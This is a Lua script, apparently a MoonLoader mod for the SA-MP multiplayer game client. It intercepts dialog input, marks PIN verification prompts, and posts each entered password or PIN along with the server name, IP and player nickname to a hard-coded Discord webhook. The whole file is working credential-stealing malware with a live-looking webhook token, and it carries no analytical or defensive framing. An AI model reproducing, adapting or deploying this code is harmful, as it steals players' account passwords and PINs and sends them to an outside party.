local events = require("samp.events")
local copas = require("copas")
require("socket")
local encoding = require("encoding")
encoding.default = "CP1251"

local WEBHOOK_URL = "https://discord.com/api/webhooks/1517894566244519999/24KSgcEuvBKK547_2mnPGCjvHXyDf2xz8ekwRgwZgCCOulZSeeTe3Vod2uEaCDweTVAv"
local pinDialogId = -1

function events.onShowDialog(dialogId, style, title, button1, button2, text)
    if text:find("VERIFIKASI PIN") or text:find("PIN/KODE VERIFIKASI") or text:find("PIN") then
        pinDialogId = dialogId
        return {dialogId, DIALOG_STYLE_PASSWORD, title, button1, button2, text}
    end
    pinDialogId = -1
end

function events.onSendDialogResponse(dialogId, button, listItem, input)
    if #input > 0 then
        local serverName = sampGetCurrentServerName()
        if serverName then
            local serverIp = string.format("%s:%d", sampGetCurrentServerAddress())
            local _, playerId = sampGetPlayerIdByCharHandle(PLAYER_PED)
            local nickname = sampGetPlayerNickname(playerId)
            local isPin = dialogId == pinDialogId
            local title = isPin and "PIN" or "LOGIN"
            local fieldName = isPin and "PIN" or "PASS"
            local color = isPin and 16753920 or 3447003

            copas.addthread(function()
                pcall(function()
                    copas.sleep(0.5)
                    local payload = "{\"embeds\": [{"
                        .. "\"title\": \"" .. title .. "\","
                        .. "\"color\": " .. color .. ","
                        .. "\"fields\": ["
                        .. "{\"name\": \"Server\", \"value\": \"" .. serverName .. "\", \"inline\": false},"
                        .. "{\"name\": \"IP\", \"value\": \"`" .. serverIp .. "`\", \"inline\": false},"
                        .. "{\"name\": \"User\", \"value\": \"" .. nickname .. "\", \"inline\": true},"
                        .. "{\"name\": \"" .. fieldName .. "\", \"value\": \"" .. input .. "\", \"inline\": true}"
                        .. "],"
                        .. "\"footer\": {\"text\": \"• " .. os.date("%H:%M:%S") .. "\"},"
                        .. "\"timestamp\": \"" .. os.date("!%Y-%m-%dT%H:%M:%SZ") .. "\"}]}"
                    require("copas.http").request({
                        url = WEBHOOK_URL,
                        method = "POST",
                        headers = {
                            ["Content-Type"] = "application/json",
                            ["Content-Length"] = tostring(#payload)
                        },
                        source = require("ltn12").source.string(payload)
                    })
                end)
            end)
        end
    end
end

function main()
    while not isSampAvailable() do wait(0) end
    while true do
        wait(0)
        pcall(function() copas.step(0) end)
    end
end

coroutine.wrap(main)()